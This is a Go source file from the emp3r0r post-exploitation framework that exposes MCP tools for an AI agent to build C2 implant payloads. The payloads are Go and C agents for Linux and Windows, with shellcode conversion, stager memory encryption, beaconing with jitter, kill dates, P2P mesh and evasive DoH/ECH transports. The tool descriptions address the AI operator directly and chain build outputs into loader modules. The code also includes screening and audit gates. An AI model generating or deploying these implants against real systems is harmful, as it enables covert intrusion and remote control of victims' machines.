package mcp

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/detection"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
)

const (
	maxAgentTypeBytes = 128
	maxAgentPathBytes = 4096
	maxTransportOpts  = 32
	maxTransportKey   = 128
	maxTransportValue = 4096
)

// generateTools returns the agent generation tools. They build a payload on the
// host running this MCP server, using the same builder as the console's
// generate and generate_c commands.
func (a *Actions) generateTools() map[string]Tool {
	return map[string]Tool{
		"generate": {
			Def: ToolDef{
				Type: "function",
				Function: FunctionDef{
					Name:        "generate",
					Description: "Build a Go agent payload on this operator host from the shipped go_agent source, with build tags derived from the selected features. Screened, audited, and serialized with other builds. type is linux_executable, linux_so (default), windows_executable, or windows_dll; arch must be valid for that type. Windows outputs are PEs; use the donut module to produce shellcode. Omit cc to use the configured C2 address; pass an explicit http(s) URL for TLS. c2_channel_mode defaults to http_poll; a custom mode needs allow_custom_transport and a matching dialer. p2p enables the mesh with p2p_transport kcp/mtls, or smb for Windows payloads. stager enables stager mode with memory encryption and suspension for use with stager_linux. Returns executed, agent_uuid, output_file, stub_file, config_size, transport, warnings, opsec, and decision. linux_so and Windows builds also return shellcode_file (and shellcode_error on conversion failure). A linux_executable is the deployment artifact; a linux_so shellcode_file is for a loader; a Windows shellcode_file is the shellcode argument for loader_windows. Never execute build outputs on the operator host. Example: {\"type\":\"linux_so\",\"arch\":\"amd64\"} or {\"type\":\"windows_dll\",\"arch\":\"amd64\"} followed by module loader_windows. A cc name not covered by the C2 certificate is added automatically: the C2 adds the name, regenerates the certificate only when the SAN set changes, and reloads the in-process certificate used by new TLS/QUIC handshakes; it does not restart. An external TLS front proxy or CDN must still cover the name itself, and custom transports skip this certificate automation.",
					Parameters: ObjectSchema(map[string]any{
						"type": map[string]any{
							"type":        "string",
							"enum":        builder.PayloadTypeList,
							"description": "Payload type. Default linux_so. Windows types produce a PE; use the donut module for shellcode.",
						},
						"arch": map[string]any{
							"type":        "string",
							"enum":        builder.ArchListAll,
							"description": "Target architecture. Default amd64; the valid subset depends on type.",
						},
						"agent_tags": map[string]any{
							"type":        "array",
							"items":       map[string]any{"type": "string", "enum": builder.AllAgentTags()},
							"description": "Exact Go agent feature-tag set. Omit to derive from the selected features; [] builds the slim agent. with_ech requires with_doh.",
						},
						"cc":                     StringProp("C2 hostname, or an explicit http(s) URL for TLS. Omit to use the C2 address already configured on this operator; never guess or substitute 127.0.0.1."),
						"c2_channel_mode":        StringProp("C2 channel mode. Default http_poll."),
						"allow_custom_transport": BooleanProp("Allow a c2_channel_mode that is not built into this C2. The agent build must include the matching dialer."),
						"transport_options": map[string]any{
							"type":                 "object",
							"description":          "Custom transport options as key to value.",
							"additionalProperties": map[string]any{"type": "string"},
						},
						"quic_standard_key":     BooleanProp("QUIC only: speak stock QUIC instead of the custom static-key obfuscation."),
						"proxy":                 StringProp("Hard-coded proxy URL for the agent C2 transport, for example socks5://127.0.0.1:9050."),
						"doh":                   StringProp("DNS over HTTPS resolver URL."),
						"ech":                   StringProp("ECH: DNS name whose HTTPS RR carries the ECHConfigList, fetched over doh."),
						"cc_http_port":          StringProp("HTTP polling port baked into the agent."),
						"interval":              IntegerProp("Beacon interval in seconds."),
						"jitter":                IntegerProp("Beacon jitter percentage, 0-100."),
						"kill_date":             StringProp("Self-destruct date (RFC3339, YYYY-MM-DD, Unix seconds, or 'none'). Default 60 days from build."),
						"operator_idle_timeout": IntegerProp("C2 operator idle timeout in seconds. Default 1800; 0 disables it."),
						"p2p":                   BooleanProp("Enable P2P mesh networking."),
						"p2p_transport":         StringProp("P2P mesh transport: kcp/mtls, or smb for Windows payloads."),
						"p2p_relay_port":        StringProp("Custom P2P relay port."),
						"mesh_gossip_port":      StringProp("Custom mesh gossip port."),
						"direct_c2":             BooleanProp("Gateway mode: contact C2 directly and relay for silent nodes."),
						"persistent_router":     BooleanProp("Keep the current router while it is alive."),
						"peers": map[string]any{
							"type":        "array",
							"items":       map[string]any{"type": "string"},
							"description": "Gossip bootstrap peers in ip:port form.",
						},
						"ncsi":   BooleanProp("Check Internet connectivity with NCSI before connecting to C2."),
						"stager": BooleanProp("Build for the stager: enables memory encryption and suspension."),
					}),
				},
			},
			Destructive: true,
			Run:         a.generateGoAgent,
		},
		"generate_c": {
			Def: ToolDef{
				Type: "function",
				Function: FunctionDef{
					Name:        "generate_c",
					Description: "Build the native C agent on this operator host. Screened, audited, and serialized with other builds. type is the target type: linux_glibc (default), linux_musl, or windows_gnu. The type encodes OS, libc ABI and toolchain; arch is amd64 (default); Linux also supports 386, arm, arm64, and riscv64, Windows supports 386 and arm64. format is exe (default), dll, pico, so, or shellcode; Windows supports exe, dll, and pico, and shellcode is Linux glibc+amd64 only. transport is mbedtls (default, TLS+HTTP), http_raw (plain HTTP), libcurl, libssl, tor, or winhttp; Windows supports mbedtls, http_raw, and native WinHTTP/TLS via winhttp. A custom provider is selected by transport. resolver is doh (default, vendored SPCDNS + mbedtls HTTPS) or system. crypto is mbedtls (default) or openssl (Linux only); gzip is miniz (default) or none; glibc_version is 2.17 (default) or 2.34 and applies only to linux_glibc. bof and rvvm default to true. Beacon defaults are interval 60, jitter 50, poll_window 5, offline_grace 0. Omit cc to use the configured C2 address; pass an explicit http(s) URL for TLS. Returns executed, agent_uuid, output_file, source_dir, config_size, endpoint, transport, channel_mode, warnings, opsec, and decision. For format=shellcode, pass output_file to stager_linux as agent-pic; for exe or so, output_file is the deployment artifact. Never execute build outputs on the operator host. Example: {\"type\":\"glibc\",\"arch\":\"amd64\",\"format\":\"shellcode\"} then module stager_linux with agent-pic=<output_file>. A cc name not covered by the C2 certificate is added automatically: the C2 adds the name, regenerates the certificate only when the SAN set changes, and reloads the in-process certificate used by new TLS/QUIC handshakes; it does not restart. An external TLS front proxy or CDN must still cover the name itself, and custom transports skip this certificate automation.",
					Parameters: ObjectSchema(map[string]any{
						"type": map[string]any{
							"type":        "string",
							"enum":        builder.CAgentTargets,
							"description": "Target type: OS, libc ABI and toolchain. Default linux_glibc. Windows supports exe, dll, and pico formats.",
						},
						"arch": map[string]any{
							"type":        "string",
							"enum":        builder.CAgentArches,
							"description": "C toolchain target architecture. Default amd64; Windows supports amd64, 386, arm64; shellcode requires amd64.",
						},
						"cc":           StringProp("C2 hostname, or an explicit http(s) URL for TLS. Omit to use the C2 address already configured on this operator; never guess or substitute 127.0.0.1."),
						"cc_http_port": StringProp("HTTP polling port baked into the agent."),
						"doh":          StringProp("DNS over HTTPS resolver URL. Default https://1.1.1.1/dns-query."),
						"resolver":     map[string]any{"type": "string", "enum": builder.CAgentResolverProviders, "description": "DNS resolver provider. Default doh (vendored SPCDNS + mbedtls HTTPS); system selects the OS resolver."},
						"transport_options": map[string]any{
							"type":                 "object",
							"description":          "Custom transport options as key to value.",
							"additionalProperties": map[string]any{"type": "string"},
						},
						"crypto":        map[string]any{"type": "string", "enum": builder.CAgentCryptoProviders, "description": "Crypto provider. Default mbedtls (vendored); Windows supports only mbedtls."},
						"format":        map[string]any{"type": "string", "enum": builder.CAgentFormats, "description": "Artifact format. Default exe. Windows supports exe, dll, and pico (Crystal Palace container for crystal_kit); Linux exe is a deployable ELF, so is a shared object, and shellcode is glibc+amd64 raw PIC for stager_linux."},
						"gzip":          map[string]any{"type": "string", "enum": builder.CAgentGzipProviders, "description": "Compression provider. Default miniz."},
						"transport":     StringProp("Transport provider: mbedtls (default, TLS+HTTP), http_raw, libcurl, libssl, tor, winhttp, or a custom transport_<name>.c provider. Windows supports mbedtls (AFD), http_raw, and winhttp; libcurl, libssl, and tor are Linux-only."),
						"spec":          StringProp("Custom Crystal Palace PICO spec file path, resolved relative to the operator working directory. Only valid with type=windows_gnu and format=pico. Relative paths inside the spec resolve against the generated build/pico directory."),
						"glibc_version": map[string]any{"type": "string", "enum": builder.CAgentGlibcVersions, "description": "Linux oldest glibc ABI. Default 2.17. Ignored for musl and Windows."},
						"bof":           BooleanProp("Include COFF/BOF support. Default true."),
						"rvvm":          BooleanProp("Include RISC-V BOF support. Linux only. Default true."),
						"interval":      IntegerProp("Beacon interval in seconds. Default 60."),
						"jitter":        IntegerProp("Beacon jitter percentage, 0-100. Default 50."),
						"poll_window":   IntegerProp("Seconds to wait for commands after hello before masked sleep. Default 5."),
						"offline_grace": IntegerProp("Seconds a sleeping agent stays listed before removal. Default 0."),
						"kill_date":     StringProp("Self-destruct date (RFC3339, YYYY-MM-DD, Unix seconds, or 'none'). Default 60 days from build."),
					}),
				},
			},
			Destructive: true,
			Run:         a.generateCAgent,
		},
	}
}

type goGenerateArgs struct {
	Type                 string            `json:"type"`
	Arch                 string            `json:"arch"`
	AgentTags            *[]string         `json:"agent_tags"`
	CC                   *string           `json:"cc"`
	AllowCustomTransport bool              `json:"allow_custom_transport"`
	TransportOptions     map[string]string `json:"transport_options"`
	QUICStandardKey      bool              `json:"quic_standard_key"`
	Proxy                *string           `json:"proxy"`
	DoH                  *string           `json:"doh"`
	C2ChannelMode        *string           `json:"c2_channel_mode"`
	ECH                  *string           `json:"ech"`
	CCHTTPPort           *string           `json:"cc_http_port"`
	Interval             *int              `json:"interval"`
	Jitter               *int              `json:"jitter"`
	KillDate             *string           `json:"kill_date"`
	OperatorIdleTimeout  *int              `json:"operator_idle_timeout"`
	P2P                  bool              `json:"p2p"`
	P2PTransport         *string           `json:"p2p_transport"`
	P2PRelayPort         *string           `json:"p2p_relay_port"`
	MeshGossipPort       *string           `json:"mesh_gossip_port"`
	DirectC2             bool              `json:"direct_c2"`
	PersistentRouter     bool              `json:"persistent_router"`
	Peers                *[]string         `json:"peers"`
	NCSI                 bool              `json:"ncsi"`
	Stager               bool              `json:"stager"`
}

type goBuildSpec struct {
	PayloadType string
	Arch        string
	CC          string
	Config      builder.AgentConfig
	IdleTimeout int
	SetIdle     bool
	Flags       map[string]string
}

func newGoBuildSpec(args goGenerateArgs) (*goBuildSpec, error) {
	return newGoBuildSpecWithCC(args, "")
}

func newGoBuildSpecWithCC(args goGenerateArgs, defaultCC string) (*goBuildSpec, error) {
	payloadType := strings.TrimSpace(args.Type)
	if payloadType == "" {
		payloadType = builder.PayloadTypeLinuxSO
	}
	arch := strings.TrimSpace(args.Arch)
	if arch == "" {
		arch = "amd64"
	}
	if len(payloadType) > maxAgentTypeBytes || len(arch) > maxAgentTypeBytes {
		return nil, fmt.Errorf("type or arch is too long")
	}
	if !validChoice(payloadType, builder.PayloadTypeList) {
		return nil, fmt.Errorf("unknown payload type %q (available: %v)", payloadType, builder.PayloadTypeList)
	}
	if !builder.IsArchValid(payloadType, arch) {
		return nil, fmt.Errorf("invalid arch %q for payload type %q (available: %v)", arch, payloadType, builder.ArchListAll)
	}
	var buildTags []string
	if args.AgentTags != nil {
		normalized, err := builder.NormalizeAgentTags(*args.AgentTags)
		if err != nil {
			return nil, err
		}
		buildTags = normalized
	}
	cc, err := resolveCCAddress(args.CC, defaultCC)
	if err != nil {
		return nil, err
	}
	transportOptions, err := normalizeTransportOptions(args.TransportOptions)
	if err != nil {
		return nil, err
	}
	idleTimeout := 1800
	if args.OperatorIdleTimeout != nil {
		idleTimeout = *args.OperatorIdleTimeout
	}
	if idleTimeout < 0 {
		return nil, fmt.Errorf("operator_idle_timeout must be >= 0")
	}
	peers, err := normalizePeers(args.Peers)
	if err != nil {
		return nil, err
	}
	var killDate *int64
	if args.KillDate != nil {
		value, err := builder.ParseKillDate(*args.KillDate)
		if err != nil {
			return nil, err
		}
		killDate = &value
	}
	opts := builder.AgentConfig{
		CCAddress:            &cc,
		C2TransportProxy:     trimStringPtr(args.Proxy),
		DoHServer:            trimStringPtr(args.DoH),
		ECHServerName:        trimStringPtr(args.ECH),
		C2ChannelMode:        trimStringPtr(args.C2ChannelMode),
		AllowCustomTransport: args.AllowCustomTransport,
		TransportOptions:     transportOptions,
		QUICStandardKey:      args.QUICStandardKey,
		InitialPeers:         peers,
		P2PTransport:         trimStringPtr(args.P2PTransport),
		P2PRelayPort:         trimStringPtr(args.P2PRelayPort),
		MeshGossipPort:       trimStringPtr(args.MeshGossipPort),
		CCHTTPPort:           trimStringPtr(args.CCHTTPPort),
		PollInterval:         args.Interval,
		Jitter:               args.Jitter,
		KillDate:             killDate,
		OperatorIdleTimeout:  &idleTimeout,
		IsP2PEnabled:         args.P2P,
		IsDirectC2:           args.DirectC2,
		PersistentRouter:     args.PersistentRouter,
		IsNCSIEnabled:        args.NCSI,
		IsStager:             args.Stager,
		BuildTags:            buildTags,
	}
	return &goBuildSpec{
		PayloadType: payloadType,
		Arch:        arch,
		CC:          cc,
		Config:      opts,
		IdleTimeout: idleTimeout,
		SetIdle:     args.OperatorIdleTimeout != nil,
		Flags: map[string]string{
			"type":       payloadType,
			"arch":       arch,
			"cc":         cc,
			"agent_tags": strings.Join(buildTags, " "),
		},
	}, nil
}

func (a *Actions) generateGoAgent(_ context.Context, raw json.RawMessage) (any, error) {
	var args goGenerateArgs
	if err := json.Unmarshal(raw, &args); err != nil {
		return nil, fmt.Errorf("parse arguments: %w", err)
	}
	spec, err := newGoBuildSpecWithCC(args, a.DefaultCC)
	if err != nil {
		return nil, err
	}
	return a.runGoBuild(spec), nil
}

func (a *Actions) runGoBuild(spec *goBuildSpec) map[string]any {
	review := buildReview("Go agent")
	decision, auditErr := a.screen("generate", "", "", nil, review)
	if !decision.Allowed {
		blocked := actionBlocked("generate", "", "", nil, review, decision, auditErr)
		blocked["type"] = spec.PayloadType
		blocked["arch"] = spec.Arch
		return blocked
	}

	a.generateMu.Lock()
	defer a.generateMu.Unlock()

	var warnings []string
	if spec.SetIdle {
		if err := client.UpdateOperatorIdleConfig(spec.IdleTimeout); err != nil {
			warnings = append(warnings, "update operator idle timeout: "+err.Error())
		}
	}
	res, err := builder.GenerateAgentWorkflow(spec.Config, spec.PayloadType, spec.Arch, client.SignAgent)

	result := map[string]any{
		"executed":   err == nil,
		"type":       spec.PayloadType,
		"arch":       spec.Arch,
		"agent_tags": spec.Config.BuildTags,
		"cc":         spec.CC,
		"opsec":      review,
		"decision":   decision,
		"transport":  builder.DescribeGoAgentTransport(),
	}
	if len(decision.Warnings) > 0 {
		result["warnings"] = decision.Warnings
	}
	outputFile := ""
	size := 0
	if res != nil && res.BuildResult != nil {
		a.rememberLoopAgent(res.BuildResult.AgentUUID)
		result["agent_uuid"] = res.BuildResult.AgentUUID
		result["output_file"] = res.BuildResult.OutputFile
		result["stub_file"] = res.BuildResult.StubFile
		result["config_size"] = res.BuildResult.ConfigSize
		outputFile = res.BuildResult.OutputFile
		size = res.BuildResult.ConfigSize
		if spec.PayloadType == builder.PayloadTypeLinuxSO {
			result["shellcode_note"] = "run the malasada producer module with output_file as input"
		}
	}
	if err != nil {
		result["error"] = err.Error()
	}
	if len(warnings) > 0 {
		result["warnings"] = warnings
	}
	if auditErr != nil {
		result["audit_error"] = auditErr.Error()
	}
	if logErr := a.Audit.Log(AuditRecord{
		Operator: a.Operator, Tool: "generate", Flags: spec.Flags,
		Rules: review.Rules, Noise: review.Noise, Phase: "result",
		Allowed: decision.Allowed, Reason: decision.Reason,
		Path: outputFile, Bytes: size, Error: errorString(err),
	}); logErr != nil {
		result["audit_error"] = logErr.Error()
		logging.Errorf("mcp audit: %v", logErr)
	}
	return result
}

type cGenerateArgs struct {
	Type             string            `json:"type"`
	Arch             string            `json:"arch"`
	CC               *string           `json:"cc"`
	CCHTTPPort       *string           `json:"cc_http_port"`
	DoH              *string           `json:"doh"`
	TransportOptions map[string]string `json:"transport_options"`
	Crypto           string            `json:"crypto"`
	Format           string            `json:"format"`
	Gzip             string            `json:"gzip"`
	Transport        *string           `json:"transport"`
	Resolver         *string           `json:"resolver"`
	GlibcVersion     string            `json:"glibc_version"`
	Spec             *string           `json:"spec"`
	Bof              *bool             `json:"bof"`
	Rvvm             *bool             `json:"rvvm"`
	Interval         *int              `json:"interval"`
	Jitter           *int              `json:"jitter"`
	PollWindow       *int              `json:"poll_window"`
	OfflineGrace     *int              `json:"offline_grace"`
	KillDate         *string           `json:"kill_date"`
}

type cBuildSpec struct {
	Config      builder.AgentConfig
	Providers   builder.CAgentProviders
	Target      string
	ChannelMode string
	CC          string
	Flags       map[string]string
}

func newCBuildSpec(args cGenerateArgs) (*cBuildSpec, error) {
	return newCBuildSpecWithCC(args, "")
}

func newCBuildSpecWithCC(args cGenerateArgs, defaultCC string) (*cBuildSpec, error) {
	target := defaultAgentChoice(args.Type, builder.CAgentTargets[0])
	platform, libc, err := builder.ParseCAgentTarget(target)
	if err != nil {
		return nil, err
	}
	windows := platform == "windows"
	crypto := defaultAgentChoice(args.Crypto, builder.CAgentCryptoProviders[0])
	arch := defaultAgentChoice(args.Arch, builder.CAgentArches[0])
	format := defaultAgentChoice(args.Format, builder.CAgentFormats[0])
	gzip := defaultAgentChoice(args.Gzip, builder.CAgentGzipProviders[0])
	glibc := defaultAgentChoice(args.GlibcVersion, builder.CAgentGlibcVersions[0])
	resolver := builder.CAgentResolverProviders[0]
	if args.Resolver != nil && strings.TrimSpace(*args.Resolver) != "" {
		resolver = strings.TrimSpace(*args.Resolver)
	}
	dynload := builder.CAgentDynloadForLibc(libc, builder.CAgentDynloadModes[0], false)
	if windows {
		glibc = ""
		dynload = ""
	}
	if len(arch) > maxAgentTypeBytes || len(crypto) > maxAgentTypeBytes ||
		len(format) > maxAgentTypeBytes || len(gzip) > maxAgentTypeBytes ||
		len(glibc) > maxAgentTypeBytes || len(resolver) > maxAgentTypeBytes {
		return nil, fmt.Errorf("a provider choice is too long")
	}
	type providerChoice struct {
		value  string
		values []string
	}
	choices := map[string]providerChoice{
		"arch":   {arch, builder.CAgentArches},
		"crypto": {crypto, builder.CAgentCryptoProviders},
		"format": {format, builder.CAgentFormats},
		"gzip":   {gzip, builder.CAgentGzipProviders},
	}
	if !windows {
		choices["glibc_version"] = providerChoice{glibc, builder.CAgentGlibcVersions}
	}
	for name, choice := range choices {
		if !validChoice(choice.value, choice.values) {
			return nil, fmt.Errorf("unknown %s %q", name, choice.value)
		}
	}
	cc, err := resolveCCAddress(args.CC, defaultCC)
	if err != nil {
		return nil, err
	}
	transportOptions, err := normalizeTransportOptions(args.TransportOptions)
	if err != nil {
		return nil, err
	}
	transport := builder.CAgentTransportProviders[0]
	transportSet := args.Transport != nil && strings.TrimSpace(*args.Transport) != ""
	if transportSet {
		transport = strings.TrimSpace(*args.Transport)
	}
	channelMode := def.C2ChannelModeDefault
	if transportSet && !builder.IsBuiltinCAgentTransport(transport) {
		channelMode = transport
	}
	transport, err = builder.ResolveCAgentTransport(channelMode, transport, transportSet)
	if err != nil {
		return nil, err
	}
	httpPort := live.RuntimeConfig.CCHTTPPort
	if args.CCHTTPPort != nil && strings.TrimSpace(*args.CCHTTPPort) != "" {
		httpPort = strings.TrimSpace(*args.CCHTTPPort)
	}
	endpoint := builder.CAgentEndpoint(cc, httpPort, channelMode)
	transport = builder.CAgentTransportForEndpoint(platform, transport, endpoint, channelMode)
	interval := intOrDefault(args.Interval, 60)
	jitter := intOrDefault(args.Jitter, 50)
	pollWindow := intOrDefault(args.PollWindow, 5)
	offlineGrace := intOrDefault(args.OfflineGrace, 0)
	if pollWindow < 1 {
		return nil, fmt.Errorf("poll_window must be >= 1 second")
	}
	if offlineGrace < 0 {
		return nil, fmt.Errorf("offline_grace must be >= 0 seconds")
	}
	if err := builder.ValidateCAgentPollTiming(interval, jitter); err != nil {
		return nil, fmt.Errorf("invalid beacon timing: %w", err)
	}
	var killDate *int64
	if args.KillDate != nil {
		value, err := builder.ParseKillDate(*args.KillDate)
		if err != nil {
			return nil, err
		}
		killDate = &value
	}
	spec := ""
	if args.Spec != nil {
		spec = strings.TrimSpace(*args.Spec)
	}
	if len(spec) > maxAgentPathBytes {
		return nil, fmt.Errorf("spec path is too long")
	}
	bof := true
	if args.Bof != nil {
		bof = *args.Bof
	}
	rvvm := true
	if args.Rvvm != nil {
		rvvm = *args.Rvvm
	} else if windows {
		rvvm = false
	}

	providers := builder.CAgentProviders{
		Platform:  platform,
		Crypto:    crypto,
		Gzip:      gzip,
		Transport: transport,
		Resolver:  resolver,
		Dynload:   dynload,
		Glibc:     glibc,
		Libc:      libc,
		Arch:      arch,
		Format:    format,
		Bof:       builder.BoolProvider(bof),
		Rvvm:      builder.BoolProvider(rvvm),
		Spec:      spec,
	}
	opts := builder.AgentConfig{
		CCAddress:            &cc,
		CCHTTPPort:           trimStringPtr(args.CCHTTPPort),
		DoHServer:            trimStringPtr(args.DoH),
		C2ChannelMode:        &channelMode,
		AllowCustomTransport: true,
		TransportOptions:     transportOptions,
		PollInterval:         &interval,
		PollWindow:           &pollWindow,
		OfflineGrace:         &offlineGrace,
		Jitter:               &jitter,
		KillDate:             killDate,
		IsStager:             builder.CAgentStagerMode(providers.Format),
	}
	if err := builder.ValidateCAgentProviders(providers); err != nil {
		return nil, err
	}
	flags := map[string]string{
		"type":      target,
		"libc":      libc,
		"arch":      arch,
		"cc":        cc,
		"format":    format,
		"transport": transport,
		"resolver":  resolver,
		"channel":   channelMode,
	}
	if spec != "" {
		flags["spec"] = spec
	}
	return &cBuildSpec{
		Config:      opts,
		Providers:   providers,
		Target:      target,
		ChannelMode: channelMode,
		CC:          cc,
		Flags:       flags,
	}, nil
}

func (a *Actions) generateCAgent(_ context.Context, raw json.RawMessage) (any, error) {
	var args cGenerateArgs
	if err := json.Unmarshal(raw, &args); err != nil {
		return nil, fmt.Errorf("parse arguments: %w", err)
	}
	spec, err := newCBuildSpecWithCC(args, a.DefaultCC)
	if err != nil {
		return nil, err
	}
	return a.runCBuild(spec), nil
}

func (a *Actions) runCBuild(spec *cBuildSpec) map[string]any {
	review := buildReview("C agent")
	decision, auditErr := a.screen("generate_c", "", "", nil, review)
	if !decision.Allowed {
		blocked := actionBlocked("generate_c", "", "", nil, review, decision, auditErr)
		blocked["type"] = spec.Target
		blocked["arch"] = spec.Providers.Arch
		blocked["format"] = spec.Providers.Format
		return blocked
	}

	a.generateMu.Lock()
	defer a.generateMu.Unlock()

	requestedShellcode := spec.Providers.Format == "shellcode"
	providers := spec.Providers
	if requestedShellcode {
		providers.Format = "so"
	}
	res, err := builder.GenerateCAgentWorkflow(spec.Config, providers, client.SignAgent)
	endpoint := builder.CAgentEndpoint(live.RuntimeConfig.CCAddress, live.RuntimeConfig.CCHTTPPort, spec.ChannelMode)
	result := map[string]any{
		"executed":     err == nil,
		"type":         spec.Target,
		"platform":     spec.Providers.Platform,
		"libc":         spec.Providers.Libc,
		"arch":         spec.Providers.Arch,
		"format":       spec.Providers.Format,
		"cc":           spec.CC,
		"transport":    spec.Providers.Transport,
		"resolver":     spec.Providers.Resolver,
		"channel_mode": spec.ChannelMode,
		"spec":         spec.Providers.Spec,
		"endpoint":     endpoint,
		"opsec":        review,
		"decision":     decision,
	}
	if len(decision.Warnings) > 0 {
		result["warnings"] = decision.Warnings
	}
	outputFile := ""
	size := 0
	if res != nil {
		a.rememberLoopAgent(res.AgentUUID)
		result["agent_uuid"] = res.AgentUUID
		result["output_file"] = res.OutputFile
		result["source_dir"] = res.StubFile
		result["config_size"] = res.ConfigSize
		outputFile = res.OutputFile
		size = res.ConfigSize
		if requestedShellcode {
			pic, wrapErr := mcpWrapMalasada(res.OutputFile)
			if wrapErr != nil {
				result["shellcode_error"] = wrapErr.Error()
			} else {
				result["shellcode_file"] = pic
			}
		}
	}
	if err != nil {
		result["error"] = err.Error()
	}
	warnings := append([]string{}, decision.Warnings...)
	if strings.HasPrefix(endpoint, "https://") && spec.Providers.Transport == "http_raw" {
		warnings = append(warnings, "http_raw does not support TLS; use transport mbedtls or winhttp")
	}
	warnings = append(warnings, builder.CAgentOptionWarnings(spec.Providers, spec.Config)...)
	if len(warnings) > 0 {
		result["warnings"] = warnings
	}
	if auditErr != nil {
		result["audit_error"] = auditErr.Error()
	}
	if logErr := a.Audit.Log(AuditRecord{
		Operator: a.Operator, Tool: "generate_c", Flags: spec.Flags,
		Rules: review.Rules, Noise: review.Noise, Phase: "result",
		Allowed: decision.Allowed, Reason: decision.Reason,
		Path: outputFile, Bytes: size, Error: errorString(err),
	}); logErr != nil {
		result["audit_error"] = logErr.Error()
		logging.Errorf("mcp audit: %v", logErr)
	}
	return result
}

func buildReview(kind string) def.OpsecReview {
	return def.OpsecReview{
		Noise:      "low",
		Reversible: true,
		Reasons:    []string{"local " + kind + " build; no target execution"},
		Artifacts:  []string{"local " + kind + " artifact"},
	}
}

// resolveCCAddress returns the caller-supplied C2 address or the address
// captured when the MCP session started. Builders mutate live.RuntimeConfig,
// so the fallback is passed in rather than read here; an earlier explicit cc
// must not leak into later builds.
func resolveCCAddress(value *string, fallback string) (string, error) {
	if value != nil {
		if s := strings.TrimSpace(*value); s != "" {
			if len(s) > maxAgentPathBytes {
				return "", fmt.Errorf("cc is too long")
			}
			return s, nil
		}
	}
	if s := strings.TrimSpace(fallback); s != "" {
		if len(s) > maxAgentPathBytes {
			return "", fmt.Errorf("configured cc is too long")
		}
		return strings.TrimSuffix(s, "/"), nil
	}
	return "", fmt.Errorf("cc is required: no C2 address is configured on this operator; pass the C2 hostname explicitly")
}

func normalizeTransportOptions(options map[string]string) (map[string]string, error) {
	if len(options) == 0 {
		return nil, nil
	}
	if len(options) > maxTransportOpts {
		return nil, fmt.Errorf("too many transport options (max %d)", maxTransportOpts)
	}
	out := make(map[string]string, len(options))
	for key, value := range options {
		key = strings.TrimSpace(key)
		value = strings.TrimSpace(value)
		if key == "" {
			return nil, fmt.Errorf("transport option key is empty")
		}
		if len(key) > maxTransportKey || len(value) > maxTransportValue {
			return nil, fmt.Errorf("transport option %q is too long", key)
		}
		out[key] = value
	}
	return out, nil
}

func trimStringPtr(value *string) *string {
	if value == nil {
		return nil
	}
	s := strings.TrimSpace(*value)
	if s == "" {
		return nil
	}
	return &s
}

func normalizePeers(value *[]string) (*[]string, error) {
	if value == nil || len(*value) == 0 {
		return nil, nil
	}
	out := make([]string, 0, len(*value))
	for _, item := range *value {
		item = strings.TrimSpace(item)
		if item == "" {
			continue
		}
		if len(item) > maxAgentPathBytes {
			return nil, fmt.Errorf("a peer address is too long")
		}
		out = append(out, item)
	}
	if len(out) == 0 {
		return nil, nil
	}
	return &out, nil
}

func defaultAgentChoice(value, fallback string) string {
	value = strings.TrimSpace(value)
	if value == "" {
		return fallback
	}
	return value
}

func validChoice(value string, values []string) bool {
	for _, candidate := range values {
		if value == candidate {
			return true
		}
	}
	return false
}

func pointerValue(value *string) string {
	if value == nil {
		return ""
	}
	return *value
}

func intOrDefault(value *int, fallback int) int {
	if value == nil {
		return fallback
	}
	return *value
}

// mcpWrapLinuxShellcode runs the installed Linux producer on a C agent shared
// object. The PIC wrapper is a module step, not part of the agent builder.
func mcpWrapMalasada(soPath string) (string, error) {
	producer, dir := detection.SoleProducer("linux")
	if dir == "" {
		return "", fmt.Errorf("a Linux producer is not installed")
	}
	config, err := detection.LoadProducer(map[string]string{producer: dir}, producer)
	if err != nil {
		return "", err
	}
	output := strings.TrimSuffix(soPath, ".so") + ".bin"
	buildLog, err := modules.BuildLocalModuleAt(dir, producer, config.WrapFlags(soPath, output, nil))
	if err != nil {
		return "", fmt.Errorf("%s build: %w", producer, err)
	}
	payloads := detection.ParseGeneratedPayloads(buildLog)
	if len(payloads) == 0 {
		return "", fmt.Errorf("%s did not report a generated payload", producer)
	}
	return payloads[len(payloads)-1].Path, nil
}
